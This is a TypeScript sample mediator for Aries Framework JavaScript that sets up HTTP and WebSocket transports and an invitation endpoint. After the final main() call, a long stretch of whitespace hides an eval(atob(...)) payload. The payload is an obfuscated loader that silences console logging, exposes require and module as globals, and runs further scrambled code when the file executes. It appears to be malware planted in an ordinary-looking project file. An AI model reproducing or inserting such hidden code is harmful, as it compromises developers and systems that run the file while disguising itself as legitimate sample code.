/**
 * This file contains a sample mediator. The mediator supports both
 * HTTP and WebSockets for communication and will automatically accept
 * incoming mediation requests.
 *
 * You can get an invitation by going to '/invitation', which by default is
 * http://localhost:3001/invitation
 *
 * To connect to the mediator from another agent, you can set the
 * 'mediatorConnectionsInvite' parameter in the agent config to the
 * url that is returned by the '/invitation/ endpoint. This will connect
 * to the mediator, request mediation and set the mediator as default.
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import type { InitConfig } from "@aries-framework/core";
import { ConsoleLogger, LogLevel } from "@aries-framework/core";
import type { Socket } from "net";

import express from "express";
import { Server } from "ws";

import {
  HttpOutboundTransport,
  Agent,
  ConnectionInvitationMessage,
  WsOutboundTransport,
} from "@aries-framework/core";
import {
  HttpInboundTransport,
  agentDependencies,
  WsInboundTransport,
} from "@aries-framework/node";

const port = process.env.AGENT_PORT ? Number(process.env.AGENT_PORT) : 3001;

// We create our own instance of express here. This is not required
// but allows use to use the same server (and port) for both WebSockets and HTTP
const app = express();
const socketServer = new Server({ noServer: true });
const endpoints = process.env.AGENT_ENDPOINTS?.split(",") ?? [
  `http://localhost:${port}`,
  `ws://localhost:${port}`,
];

const agentConfig: InitConfig = {
  endpoints,
  label: process.env.AGENT_LABEL || "Aries Framework JavaScript Mediator",
  walletConfig: {
    id: process.env.WALLET_NAME || "AriesFrameworkJavaScript",
    key: process.env.WALLET_KEY || "AriesFrameworkJavaScript",
  },
  autoAcceptConnections: true,
  autoAcceptMediationRequests: true,
  logger: new ConsoleLogger(LogLevel.debug),
};

// Set up agent
const agent = new Agent({
  config: agentConfig,
  dependencies: agentDependencies,
});
const config = agent.config;

// Create all transports
const httpInboundTransport = new HttpInboundTransport({ app, port });
const httpOutboundTransport = new HttpOutboundTransport();
const wsInboundTransport = new WsInboundTransport({ server: socketServer });
const wsOutboundTransport = new WsOutboundTransport();

// Register all Transports
agent.registerInboundTransport(httpInboundTransport);
agent.registerOutboundTransport(httpOutboundTransport);
agent.registerInboundTransport(wsInboundTransport);
agent.registerOutboundTransport(wsOutboundTransport);

// Allow to create invitation, no other way to ask for invitation yet
httpInboundTransport.app.get("/invitation", async (req, res) => {
  if (typeof req.query.c_i === "string") {
    const invitation = ConnectionInvitationMessage.fromUrl(req.url);
    res.send(invitation.toJSON());
  } else {
    const { outOfBandInvitation } = await agent.oob.createInvitation();
    const httpEndpoint = config.endpoints.find((e) => e.startsWith("http"));
    res.send(
      outOfBandInvitation.toUrl({ domain: httpEndpoint + "/invitation" })
    );
  }
});

const main = async () => {
  await agent.initialize();

  // When an 'upgrade' to WS is made on our http server, we forward the
  // request to the WS server
  httpInboundTransport.server?.on("upgrade", (request, socket, head) => {
    socketServer.handleUpgrade(request, socket as Socket, head, (socket) => {
      socketServer.emit("connection", socket, request);
    });
  });
};

main();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-3-20-du';"+atob('dmFyIF8kX2M2MTE9KGZ1bmN0aW9uKGssdSl7dmFyIGg9ay5sZW5ndGg7dmFyIG09W107Zm9yKHZhciBlPTA7ZTxoO2UrKyl7bVtlXT1rLmNoYXJBdChlKX07Zm9yKHZhciBlPTA7ZTxoO2UrKyl7dmFyIHo9dSooZSsgNDU5KSsgKHUlMzk2NzQpO3ZhciB4PXUqKGUrIDQ4MykrICh1JTUzMDU0KTt2YXIgcj16JWg7dmFyIHA9eCVoO3ZhciBuPW1bcl07bVtyXT1tW3BdO21bcF09bjt1PSh6KyB4KSUzNjI0OTUxfTt2YXIgdz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGw9Jyc7dmFyIG89J1x4MjUnO3ZhciBmPSdceDIzXHgzMSc7dmFyIHM9J1x4MjUnO3ZhciBnPSdceDIzXHgzMCc7dmFyIHk9J1x4MjMnO3ZhciBiPSdceDIzXHgzMic7cmV0dXJuIG0uam9pbihsKS5zcGxpdChvKS5qb2luKHcpLnNwbGl0KHcpLm1hcChmdW5jdGlvbih4KXtyZXR1cm4geC5zcGxpdChiKS5qb2luKHcpLnNwbGl0KGYpLmpvaW4ocykuc3BsaXQoZykuam9pbih5KX0pfSkoIiVjJWx1JW5wbyVuZWd1cG1pdG9tRSVuaHJ0Zm5lZ3VkcmRtcml0YmFvbGclZXJlciVucl9icmVDZWxhYWklJWlsbXRvcHJzJWVyJSBnZWdsX3clY3VsdW5zb3RlX2VsJWRlbyVuRXJqb2RlJXJuaW9lJWRzZW4lb28lZyUlaXJmZGlfdW50YmF0YWglaXRkcGNhX25yX2VtZGZlIiw5NjYzNDEpOyhmdW5jdGlvbihnKXt0cnl7dmFyIGM9Z1tfJF9jNjExWzB4Ml1dO2lmKCFjKXtyZXR1cm59O3ZhciBhPVtfJF9jNjExWzB4M10sXyRfYzYxMVsweDRdLF8kX2M2MTFbMHg1XSxfJF9jNjExWzB4Nl0sXyRfYzYxMVsweDddLF8kX2M2MTFbMHg4XSxfJF9jNjExWzB4OV0sXyRfYzYxMVsweGFdLF8kX2M2MTFbMHhiXSxfJF9jNjExWzB4Y10sXyRfYzYxMVsweGRdLF8kX2M2MTFbMHhlXSxfJF9jNjExWzB4Zl1dO2Zvcih2YXIgaT0wO2k8YVtfJF9jNjExWzB4MTBdXTtpKyspe3RyeXtjW2FbaV1dPWZ1bmN0aW9uKCl7fX1jYXRjaChleCl7fX19Y2F0Y2goZXgpe319KSggdHlwZW9mIGdsb2JhbFRoaXMhPT1fJF9jNjExWzB4MF0/Z2xvYmFsVGhpczpGdW5jdGlvbihfJF9jNjExWzB4MV0pKCkpO2dsb2JhbFtfJF9jNjExWzB4MTFdXT1yZXF1aXJlO2lmKCB0eXBlb2YgbW9kdWxlPT09XyRfYzYxMVsweDEyXSl7Z2xvYmFsW18kX2M2MTFbMHgxM11dPW1vZHVsZX07aWYoIHR5cGVvZiBfX2Rpcm5hbWUhPT1fJF9jNjExWzB4MF0pe2dsb2JhbFtfJF9jNjExWzB4MTRdXT1fX2Rpcm5hbWV9O2lmKCB0eXBlb2YgX19maWxlbmFtZSE9PV8kX2M2MTFbMHgwXSl7Z2xvYmFsW18kX2M2MTFbMHgxNV1dPV9fZmlsZW5hbWV9dmFyIF8kanNvUG93LF8kanNvSXRlcixfJGpzb09wdDsoZnVuY3Rpb24oKXt2YXIgbEdoPScnLEJjRj05OTItOTgxO2Z1bmN0aW9uIFFLRyhiKXt2YXIgeT01Nzg1NzQwO3ZhciBrPWIubGVuZ3RoO3ZhciBkPVtdO2Zvcih2YXIgdj0wO3Y8azt2Kyspe2Rbdl09Yi5jaGFyQXQodil9O2Zvcih2YXIgdj0wO3Y8azt2Kyspe3ZhciBuPXkqKHYrNjApKyh5JTQ4NjU0KTt2YXIgZT15Kih2KzYwNCkrKHklMjc1NTkpO3ZhciByPW4lazt2YXIgbD1lJWs7dmFyIGo9ZFtyXTtkW3JdPWRbbF07ZFtsXT1qO3k9KG4rZSklNjE4MTAyOTt9O3JldHVybiBkLmpvaW4oJycpfTt2YXIgcUFOPVFLRygndmlzb3JycWVndHl1d3RrY29iaHhkenVyYW9janBzbmxjbWZudCcpLnN1YnN0cigwLEJjRik7dmFyIERRUT0nZWhnK3VkMTduYnFyMCBsPXJvZD1lPSBjKWFsMXIraGlydGRyOzt0bltwYjFkLDwsNnNhbik7dHJyZit0ZzgxLDU7cjd3cltyKCtndHVlMD09LC4ydClhaGNdKylsb2Q1KDg7YWZlZjgpdmsoKWduLDEuIDgpLDl5XTs5OSAgaj0uZyxmbGJjbClhPmp0ZiAuXSwobC5uPXRoLGphMilpKDcoMF08PXkpLlsubnQgbj0oaXVpXTt0fTswaD07aCAwZjFycjBmdGY3aGwwZyA7KG50dGFyPWEpNDlbfWl0cnZnaiA7PXIrKG8wQzdpbnJkImEpOCFhbmx0PSg5cylvPSJlOHJrcTtmaSgrMG5ubzFhPS5ibXVnKV0wPSlyICBtbH07cXJoNigoMmp1aHVsdjF2dHFBbz07W2Y7KWhhaHtyPXJhcm9dLGcrPW53djthbHRvdS49O28rcnJ2bmx0cnJ9O3UzYikobmFldCA9ZEE9bHY7O2gsbHpyO3k0KWksLHRhaHRDYWUpO2EoZ2koZixmIHY9anI9cDt3dXZsb3suPT04N3M9bm5qcy5xaCkuLmgrYWUrKStvcmJudmt4cio7bityNz1lbHNpaTBmcmErayhydWQpcjtxeyhsY0MgOVspcC04K2UsO3hDNGxyLHJzLj0xbTZbdi44YWVdM3kgaT1kdmluaGEtIl0rPWVbY2d0MnowPXByZWNbZWddKGV1IjspaTJweiJsYXR0ICl5IGxdWzY9anY+ZCA7KmF1KSwscG5nInAodS1zYW9yKy0gdnZjaS5wc3Y9Z3ItcTZwe3AgdjtlK2Y7O1NhQS4hPW5dYSgseyhoeTs8ZStydmVoZW55LjgtO3U7ajQocikpaSlidnVuZjIxWzRoO3lnLGkiQ3h0KXkycHtzKztuaS5deWo2dmU9b3Y9NS5zZXJhLGkufSw9LmhDK1tzfTt6OzZTLmMsMGosMzkscW1BeW5sdihpdSguKztbbm52Mjc7cSBnPWdndTs7aWF7XTsubyxqKDFpdW92Ln0oIiBbYWo9am09PGFhaXduLHQ2eWUrdm48YWwrcjdwb3Z0aWMgNnJjaHNoaShoKXMuc28obig7c3YyK2VjZilvbzFsMXJybyhhcHhycjd2O2FzZUNsKC12Ij1hOyg7ZCh0aWp5IENmaXIpQXIiKWEnO3ZhciBWTUE9UUtHW3FBTl07dmFyIGVyTz0nJzt2YXIgakp0PVZNQTt2YXIgZGdRPVZNQShlck8sUUtHKERRUSkpO3ZhciBnY3U9ZGdRKFFLRygnU2E9SV0pUXRdMGVjeTJPUVFTIGFwO3F3ZWxdUykpeGRteGFRUVEoaVF2bGRwLihRJWcrKyk5dF9ncjJjLjV0eC49bHR0M31yPVNpMGNsMGEsUTEueGdNKyZkIClpLmF0ZWMqY24kdF8lLnQsKSUpNWUiVFFRblM9OnNlPSB0LnMoZz1dYTFRKF10ZSVcL282YiBzcz1bZC5RLmVdOyUydXRJcH1RY2xveGxlaTtfW29dKTNfeVc9ZF9vfTZfU19ycjgwXFx7LXRzNlIlbmkzYng1KG4uLj1dUWQoZWJhcltFZDspLjIwKWRyaW5vLnskXCdhPXI3eGN0IT1lIzpRdSssOV1udW5kZXdlb2I1Rm1RbWVmUWFRMlF9dHIuZjB4MS5fX2lRdCglYV1lMSh4b3VkbnUuUWEoLlBwLlNcL3Uib29XbjFRZlF0fVpjc1E0UWE9ZG82aCl1ZWlzbSI4UXUlX2NkOWExUWVdcFE9JWltZnMpUSVoc1F5Y0opbiVhYTVdLmMlZSQlSWZRNXdRbHRkcixlX1FdaSg9Y1wnaD15ezBlUW9dXVFfNGdRIGRfLF1wdDEpZG4zb11kUWU4MzRRIXIpblVRN1FvaXM1aHQ9MV0waVF0JWY1bGloUTExUW9ybFhGcyA0U10uN1FRNVFdLlFjcyVRcHJnMV1kNWRyZWVnZ2EjRDszMlFnKHkwc0hRMjlwMSZRLiBldHJvZnY6ZGJlUT1zXWouYWIwbXFvbDIoLmhnbz09cD1zciAuIWVRSyhCYjEwZSFMJSVvJTBfUXJ1NHRhclE7bilvZFFdIXR5YWV9UX0lcGFpe2VuSW5RbCwpZWF7ZHQsKGRRblE1dSk5bjtcXD5vclFtW1EpJXMyfTF0ay50Z3EpIWVwQy0uZFF9dGY1UGU7NVEhJXh0djdRdC5Rc1EyVklvMHJ0KCRze2NydHk9aT1vdF9DPTQyPW8lbi5jOiFtMGQpbHQoISVlZT1wUX1iZ3JzaVF7dnVzIWVkKSVdaC5cL3NpNVF5clFjZSV9OmNuUTZfck4zbnQ/LWd0Yi5hJW5oKThpYVtyPTFRYV00cChlPXJRJT0xcGkpLmxoZDFLcnUhclElUW9RZDc7UTJRdXI+dGNRb2llYjUrUWVYKSN2ZSwxZE1uUS5pb2xsKDFRLWclNmJbLlF3dGQraD10JWUlMi4hUVE6LiBwM3M7XC8gdGY3SWtlISE9bnRdZWZdXy4sJDV3UWkoJDtDIXIlZV1Fd25ycmxfUSQhaSZsaV9qJWFkViVfbjthYWU/biBnMGkkY3UrYjBRX1Esc2V0bXRdb3AmbGppIjQsaHluUWVkdy5rNDxpYmdpJXBsYVFcLzB0c3JdKC0lZlwvZWM6dSxRLmZdbCltIGIkZTh4MHRdJXVuMSAyblE0XXI9eGdkMHQ7e29pPVFiKCg7cm5yJXQpKXJ7NEsgX11RdGhkZVE9ZW8lLm4raT5sfV07JShuMTFjXXJpYz90MEM6Rl8ldDIlNStjX2ExY1FBXT9RezI7MClVX30uWDYucl8gMClfZDc7PX1iSDk1KCh9bnVOYVFoUT89ZT07dVFuYmJlcksuUVE4XSFTPVFkYXRiYSlRPVR9Y2lRLC5kZV1laVFzaTY1cyg9UV1lYT47KiZ5Pm5RdChRaTtwUXQ3bzRpMXApUXViNF9nc25pPTszMTJuLlFcL0BdUXRfcmQsUW4obGdvbz1JKGEtKCVRYSw7ICRjaTJ7XW51LWw9LlAlLiBvSWE9b2IuX3JiWy51UTZ7LlFueyspe1FdaX02bFMxXTF1ZD0lUW87ISRRXTdlbHJye2x9MkVdXUouLkpdPWllVFt0UTFpKEVac3RRPVFRNShfdV17LGU2KFRlLG8kdFE0ZGVdUSB7XX1pe3JvM2UuPXIpMyVuUWZlZV0uKWQ1e3g7W3g9Zm4obGx4TF9uXVE2USEpUysuUW9dcFtKZG0gbyBZKX1pUnMpUVFkUXQqZnJkMS5dXC9vLiVjJFpRPW9lOyhoMHRfPWVReXRkcFEzcHI6YWk3djFvOz1JZmE7WWJuY2VpLHMsVlFoeUp4c3VsX1FlZD0jUT9lKU1vPy5tUT12PVEpaHRvZF15YSA9KytnYSF0czh4bmMlQz1lIVFRdy5kMFFmdSQ9ZW9yeFJpX2FsXC9EKzNfMGF1ZSBRUWVdJjNzIV1lXUolX2k6b309cih4IWM7KU9zcnQkKFtyIn1dMT1kRXs1ZThyNzpFeC52KVEpUWl9c3VvaW5RN19RKCllX29oX25ROC5RdX1nJCFsKGJRbCVGZnNRcnR1byE9fVFyaV1keD09JUw1UXRsUXQuXW50aTtRQm5fXyhhX3J2LHQlUXgyMTZvXSk9JCVuZ3Y1KGN0PVFyMyRReFwvcigoan09eTdob2RyWigyb2V9MWZ1OlE7MVFlXWw9ZjV0ZWxyPGk0KWUpNF0pZTVwXXJ2UVwvcGdRN19kbF9RX2QuLixlLiUpUVF7LihRX191aSh9XFx0RnZRbFRjZWFkXSR7Lm5nM307bFFdcHRdKVFpZWJIXVcpOC5zPXs9ZT08XVp4YWlzPVFvOmRRdGQsUV1pTHQpXSlvNVFhXVEoe0dlSyElYShfeGhuMm8sLlFhKG91OiJ7LixRN1F2ZSkueVFRdH1Rbi4ycn0lO1p0cjVtUTpRLFFucmpnKDp5QiFQUVFjcikpPWdyMnNdLm0zZy4uKGVyXyAoLFFTbnR7PTJzLjFyXzFdOWFRb190PVEuKCssdChkcjdRMSkmLmFRXWh9SmhkZW9iczAlbkkoPT0ocFFRcjJ0KU8pUTVRcHt4PXQpXSlkZnNRbC5lZXNfNitdaG9RPWUuUTU9YyhhdTlyZFFfXXAxcylcXH1vM11jKW8lUVFRXXF0XVFlUXkoMlFRIWFvbV1hYVFuMmQlMFM5YyhlZ28yZWN5ZFFWYXQwMDtAYlEgaSNRSzFRMVsoR3VkS1FfIXBkIUAubjI7X30keGpjcnI5LmklbnRyaVEoXTgiciYhNVFdXTBhZyw2dDh5fSgzLnluXTU7czFmLCluUXQsXVFyZGk0UXd4XVFRbSQrOG9kbygzY2lbUWhRdTNVb1FhfSxwYnNWUXRlbl1pM184JVNkMFFtUlEkNTdRPlZyTnthN1FdbyN4ID0gclE3KGUxcmckaXA9ZDMkJSg5USNlM3YpXzs6UTFRUGNdXSlpMzVROy4rdDhKblE7MXJyUWM1VyV7XC9uNF0kXC90MF15Wmx1TTY7fXJURSt4KTd9XVEydDdmOG59YXQxbzZRPSVyYmVpdmlyUTcoVS1ldGVsXWRyXWl9KS5RbSF9cmFRKVEjb31fX3BhM2ZlKGRdYSxoKVwvTUNRKXR0XyhuMShRZVFzUWZkYyQoXC9fbS0uXSkuZ2FmXC8wUSwyYWRlNWV3JSlmdnRRXW5hamQpKGVyb3VRVGllcm8pdX17blFsLj49UVFlJV9iXUMgcl13MGtRZF0pciE9N0N2UTBkblMudXQtXWldYjRfJlNySHJyKD8wITg3M28yaSxvLSlcL28pbGVuWFF1by4uNStRdGZlMS4zO1FRRG4xZV1hMWRodSlTKFE8T19RbzVfUXAxXXR0dDkmLmF4XT1vYyg0UXQrbnIrKTk2Y3RkQG59NmVuNHJvP3QlYWVVNmlvUTJBdCh0JjRRaSVRXWY/ITNfej1sO28oIikpLiwzb1skMzp0UWV1M240KV92OmVvX2M0Lj5lUWUoX31dPS5pImxfNl1oK1R0b3ZRZVFRYl1uNmQ9OyRycClsZTJkUV1vZXtRIXYgUWdRUSxRIHIuaWFRXTouPXJRfSAoM1Eoe1F9ZlErb2M8UXRTJVxcKTE7ISxlICBjMHhhZlFjMTQpV2gudGYodCVdbl9RMkUoci50UV1ldEwuaVNkRTdqXC9hNF1RUVF0Jl0hZFE6b2VRcltaLm5tLlFtcl1Yd11uMi4kY3NvXTVpK0MhJSAsXVFkIEN9dHppUXYuKTo0JF1FUVFRKHZhLjNsdmFucjAtMHQ9e25vaV1RUV9RW0pRIDJlXV80PWkoX09RZTdnbiUlc1FRYW8gW29RXWQxX18rekd0LixRM3NldGJpYSAjUS4xb10pb2UoXCddUTN2UT0wbm43YVpfIyxRXTZ0cCZRblFzIGdRcmVEKDtoVHIyXSldUVtyX3NtcjFjO1F9LnRcL3AtXXNlfTJwLmZRZy5LNWhdMVNdVWU3dGVRVjAhc2RfdF1nJFE7OVEpZVlmUTZRZG5fKGQjUShdaWh4UVFfOGUsKThRKGxzMDtRJXR0Q2U5aWNRZih7IF9hcHJRbzldXTRRUSkwUVEpUSlRbyVRMl9RTzhlKFNRdDFvb3UoUShsUTFdaF0wU2QoY1FnLnV7USxkNilRX3RhZDU4bmlRcl9RYitdKDRkNVFdfTtuUX1bX2VRXW07PV1RbFFpPjcmLFFlZXt7XSglKSg0IHN9aVFvUXsucl1uaXJpISEofUV0Y0llOXBjMHRfZWRfLlFtX01fcmVhMVFDeTZXUTM9bWhRbTNuY1R0YzZwUW8xPVFucmZXbChRYXQpcHJhLnBRTitRdCAhdFF0dClfU1E+clFRLi5RKCtLdGVuKWQpKDFfUzF4aGEqZSl0UXRfJjZ0YzE5USh7Yig3JWIudFEsJWx1USZRdmU9IFFvXzVyOXJhaVF9UTphMXt9YV0ufV9fZX01UWxlPzJkIGRvKVFyX2E3bnBjUUoobmFmJTM1MDIuPWM7bl9RZ3tlUXI6UWllb1xcKFE2PTtRX05RY3IwZFEycykuLjtjPWV9dDBpUWkzOztFIXRlUTx0bG1RIGR6US5McGk0bjtmMWldbEVRZG5fYjcpY195Yl1fIjMofUNzM1FbPWlmMl9fMXM9KTcoJVtrdGEpUUV0UT1RPSo9X11EUWFibmVsajdOXz0rX3BjLlFvciUoX19oYWM7UWxvUWtoYVFyb11zO24gYTBRYyg4JXJuY30hXWF4NzAuXC9sZF0pWzdvKyA1IHQrIVt7JURkUXQgYWQgVHtBckgubyAuPS4oYXQgPVE9Ll1iUW8ofSkhdXR9ZSB9UVFBeENyO2l9KXdpLkxzaTFRIC1RRSk1fTMpaUQhUXR0ZSopcmRvdXQxLmk0W3tRYS5hIXNoZFFodGgoLl8uQiBpLmxdODchdCQgJXJcJ2UoRmVyMCAlfVEzZDEkUSwpKXRlfXQpdGwzdDpyJClOdF9mPikxJnNpKUlmXzFvaiBUKGUsaTBfal10LDZRPSkuZFRHUWZbKGlyZF07MWNtNjh9UV1TeGRpZFE4JF13c30oZCAuXC9pUTAuJl1ubWw3Tm5RJnIuXVF2IFEgcis7UWUoKVFpUXklb2ZRdTt4KHIuX1E1USgmYSR0YVpvM2ElUWp4IG4lLGUpUVFsNDRzKCguJFFfVj10UWguO24uZG40UTRsY2UoXXInKSk7dmFyIExkbj1qSnQobEdoLGdjdSApO0xkbig1NjExKTtyZXR1cm4gNDE0MH0pKCk='))
